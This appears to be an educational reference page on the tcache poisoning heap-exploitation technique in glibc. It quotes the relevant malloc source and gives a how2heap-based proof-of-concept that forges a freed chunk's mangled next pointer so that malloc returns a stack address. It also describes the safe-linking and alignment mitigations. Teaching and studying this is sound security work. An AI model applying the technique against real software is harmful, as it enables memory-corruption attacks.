# tcache poisoning

> Overwrite a freed chunk's `next` (fd) pointer so the next `malloc` of that size returns an attacker-chosen address.

## Mechanism

!!! note "Invariant abused: `tcache_get` trusts `entries[tc_idx]` and the chunk's `next` blindly"
    The tcache single-linked freelist is serviced with almost no validation.
    A freed chunk is just a `tcache_entry` whose first word is the forward
    pointer to the next free chunk:

    ```c
    typedef struct tcache_entry
    {
      struct tcache_entry *next;
      /* This field exists to detect double frees.  */
      uintptr_t key;
    } tcache_entry;
    ```

    `tcache_get` simply pops the head and promotes `e->next` to be the new
    list head — it never checks that `e->next` points into the heap or names
    a real chunk:

    ```c
    static __always_inline void *
    tcache_get (size_t tc_idx)
    {
      tcache_entry *e = tcache->entries[tc_idx];
      if (__glibc_unlikely (!aligned_OK (e)))
        malloc_printerr ("malloc(): unaligned tcache chunk detected");
      tcache->entries[tc_idx] = REVEAL_PTR (e->next);
      --(tcache->counts[tc_idx]);
      e->key = 0;
      return (void *) e;
    }
    ```

    So if a UAF/overflow can write the `next` field of a queued chunk, the
    second allocation of that size returns the forged address. Unlike fastbins,
    there is **no size-field check** at the target, so any aligned writable
    address works. On glibc ≥ 2.32, `next` is stored mangled via
    `PROTECT_PTR`, so a heap-address leak is required to forge it (see
    Mitigation).

## Walkthrough

Reference: shellphish how2heap `tcache_poisoning.c` (glibc 2.35). The poison
write must account for safe-linking: the target is XOR-mangled with
`(long)b >> 12`.

```c
size_t stack_var[0x10];
size_t *target = /* a 16-byte-aligned slot in stack_var */;

intptr_t *a = malloc(128);
intptr_t *b = malloc(128);
free(a);
free(b);                       // tcache list: [ b -> a ]

// VULNERABILITY: assumes the address of b is known (heap leak on 2.32+)
b[0] = (intptr_t)((long)target ^ (long)b >> 12);   // mangle next -> target

malloc(128);                   // returns b; list head advances to `target`
intptr_t *c = malloc(128);     // returns `target`
assert((long)target == (long)c);
```

**Expected output:**

```text
The address we want malloc() to return is 0x7ffe........
...
Now the tcache list has [ 0x.....2a0 -> 0x.....290 ].
Now the tcache list has [ 0x.....2a0 -> 0x7ffe........ ].
1st malloc(128): 0x.....2a0
2nd malloc(128): 0x7ffe........
We got the control
```

!!! warning "Two glibc hardening patches change the recipe"
    - Patch `77dc0d86` (count check) means in some setups you must create and
      free **one extra padding chunk** before hijacking the `fd`.
    - Patch `a1a486d7` introduced safe-linking + the `aligned_OK` check, so a
      **heap-address leak is now mandatory** and the target must be
      16-byte aligned.

## Mitigation

- Safe-Linking (glibc ≥ 2.32) mangles `next` as
  `PROTECT_PTR(pos, ptr) = ((pos >> 12) ^ ptr)`, forcing a heap leak.
- The `aligned_OK` check in `tcache_get` aborts with
  `malloc(): unaligned tcache chunk detected` on a misaligned forged pointer.
- The `key` field plus the `free(): double free detected in tcache 2` check
  raises the bar against the double-free variant used to set up the poison.

## References

- [how2heap — tcache_poisoning.c (glibc 2.35)](https://github.com/shellphish/how2heap/blob/master/glibc_2.35/tcache_poisoning.c)
- [glibc 2.35 malloc.c — tcache_get / tcache_entry](https://github.com/bminor/glibc/blob/glibc-2.35/malloc/malloc.c)
- [CTF-Wiki — tcache attack](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/tcache-attack/)
